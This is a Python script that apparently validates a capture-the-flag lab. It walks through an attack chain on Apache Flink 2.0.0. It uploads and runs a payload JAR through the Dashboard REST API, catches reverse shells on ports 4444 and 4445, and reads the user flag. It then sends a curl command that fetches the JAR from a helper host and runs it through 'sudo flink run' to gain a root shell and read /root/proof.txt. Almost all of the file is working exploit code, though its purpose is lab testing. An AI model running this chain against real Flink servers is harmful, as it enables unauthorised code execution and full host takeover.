#!/usr/bin/env python3
from __future__ import annotations

import json
import queue
import socket
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

BASE_URL = "http://127.0.0.1:18081"
JAR_PATH = Path("labs/flink/tests/payload/target/flink-validation-payloads-1.0.0.jar")
CALLBACKS: queue.Queue[socket.socket] = queue.Queue()


class JarServer(BaseHTTPRequestHandler):
    def do_GET(self) -> None:
        if self.path != "/flink-validation-payloads.jar":
            self.send_error(404)
            return
        content = JAR_PATH.read_bytes()
        self.send_response(200)
        self.send_header("Content-Type", "application/java-archive")
        self.send_header("Content-Length", str(len(content)))
        self.end_headers()
        self.wfile.write(content)

    def log_message(self, format: str, *args: object) -> None:
        return


def accept_callback(listener: socket.socket, label: str) -> None:
    try:
        connection, _ = listener.accept()
        CALLBACKS.put(connection)
    except Exception as error:
        raise RuntimeError(label + " callback failed") from error


def read_until(connection: socket.socket, marker: bytes, timeout: int = 40) -> str:
    data = bytearray()
    deadline = time.monotonic() + timeout
    while marker not in data:
        remaining = deadline - time.monotonic()
        if remaining <= 0:
            raise TimeoutError("Timed out waiting for " + marker.decode())
        connection.settimeout(min(2.0, remaining))
        try:
            chunk = connection.recv(8192)
        except socket.timeout:
            continue
        if not chunk:
            break
        data.extend(chunk)
    text = data.decode("utf-8", errors="replace")
    if marker.decode() not in text:
        raise RuntimeError("Shell closed before marker " + marker.decode() + ": " + text[-3000:])
    return text


def upload_and_run() -> str:
    boundary = "----TTPFlinkUploadBoundary9a7b"
    jar = JAR_PATH.read_bytes()
    body = (
        b"--" + boundary.encode() + b"\r\n"
        b'Content-Disposition: form-data; name="jarfile"; filename="flink-validation-payloads.jar"\r\n'
        b"Content-Type: application/x-java-archive\r\n\r\n"
        + jar
        + b"\r\n--"
        + boundary.encode()
        + b"--\r\n"
    )
    request = urllib.request.Request(
        BASE_URL + "/jars/upload",
        data=body,
        headers={"Content-Type": "multipart/form-data; boundary=" + boundary},
        method="POST",
    )
    with urllib.request.urlopen(request, timeout=30) as response:
        uploaded = json.loads(response.read().decode("utf-8"))
    if uploaded.get("status") != "success" or not uploaded.get("filename"):
        raise RuntimeError("Unexpected Flink upload response: " + repr(uploaded))

    jar_id = Path(uploaded["filename"]).name
    run_body = json.dumps({
        "entryClass": "com.trytopwn.flink.UserShell",
        "parallelism": 1,
        "programArgsList": [],
    }).encode("utf-8")
    run_request = urllib.request.Request(
        BASE_URL + "/jars/" + urllib.parse.quote(jar_id) + "/run",
        data=run_body,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(run_request, timeout=60) as response:
            body = response.read().decode("utf-8", errors="replace")
            raise AssertionError(
                "Expected Flink to reject the shell-only JAR after its main method ran; "
                f"received HTTP {response.status}: {body[:1500]}"
            )
    except urllib.error.HTTPError as error:
        body = error.read().decode("utf-8", errors="replace")
        if error.code != 400 or "No jobs included in application" not in body:
            raise RuntimeError(
                f"Unexpected Flink shell-only JAR response HTTP {error.code}: {body[:1500]}"
            ) from error
        print("PASS: Flink reports the expected no-job response after invoking the shell-only main class.")
    return jar_id


def main() -> None:
    if not JAR_PATH.is_file():
        raise SystemExit("Validation JAR is missing; build labs/flink/tests/payload first")

    overview = json.load(urllib.request.urlopen(BASE_URL + "/overview", timeout=15))
    if overview.get("flink-version") != "2.0.0":
        raise SystemExit("Unexpected Flink version: " + repr(overview))

    listeners = []
    accept_threads = []
    for port, label in ((4444, "david"), (4445, "root")):
        listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        listener.bind(("0.0.0.0", port))
        listener.listen(1)
        listener.settimeout(180)
        listeners.append(listener)
        thread = threading.Thread(target=accept_callback, args=(listener, label), daemon=True)
        thread.start()
        accept_threads.append(thread)

    http_server = ThreadingHTTPServer(("0.0.0.0", 8000), JarServer)
    http_thread = threading.Thread(target=http_server.serve_forever, daemon=True)
    http_thread.start()

    user_shell = None
    root_shell = None
    jar_id = None
    try:
        jar_id = upload_and_run()
        user_shell = CALLBACKS.get(timeout=150)
        user_shell.sendall(
            b"printf '__TTP_USER_BEGIN__\\n'; id -un; cat /home/david/local.txt; "
            b"printf '__TTP_USER_DONE__\\n'\n"
        )
        user_output = read_until(user_shell, b"__TTP_USER_DONE__")
        manifest = json.loads(Path("labs/flink/flags/manifest.json").read_text(encoding="utf-8"))
        user_flag = manifest["flags"]["user"]["value"]
        if "david" not in user_output or user_flag not in user_output:
            raise AssertionError("User callback did not prove david and the exact User Flag: " + user_output[-3000:])

        user_shell.sendall(
            b"curl -fsS http://host.docker.internal:8000/flink-validation-payloads.jar "
            b"-o /tmp/flink-validation-payloads.jar && "
            b"sudo -n /home/david/flink/bin/flink run "
            b"-c com.trytopwn.flink.RootShell /tmp/flink-validation-payloads.jar "
            b">/tmp/flink-root-cli.log 2>&1 &\n"
        )

        root_shell = CALLBACKS.get(timeout=150)
        root_shell.sendall(
            b"printf '__TTP_ROOT_BEGIN__\\n'; id -u; id -un; cat /root/proof.txt; "
            b"printf '__TTP_ROOT_DONE__\\n'\n"
        )
        root_output = read_until(root_shell, b"__TTP_ROOT_DONE__")
        root_flag = manifest["flags"]["root"]["value"]
        if "\n0\n" not in "\n" + root_output or "\nroot\n" not in "\n" + root_output or root_flag not in root_output:
            raise AssertionError("Root callback did not prove UID 0 and the exact Root Flag: " + root_output[-3000:])

        print("PASS: native Flink Dashboard JAR upload executes as david and exposes the User Flag.")
        print("PASS: sudo-authorized Flink CLI executes a second JAR as root and exposes the Root Flag.")
    finally:
        for connection in (user_shell, root_shell):
            if connection is not None:
                try:
                    connection.sendall(b"exit\n")
                    connection.close()
                except OSError:
                    pass
        for listener in listeners:
            listener.close()
        http_server.shutdown()
        http_server.server_close()
        http_thread.join(timeout=5)
        if jar_id:
            try:
                request = urllib.request.Request(
                    BASE_URL + "/jars/" + urllib.parse.quote(jar_id),
                    method="DELETE",
                )
                urllib.request.urlopen(request, timeout=10).close()
            except Exception:
                pass


if __name__ == "__main__":
    main()
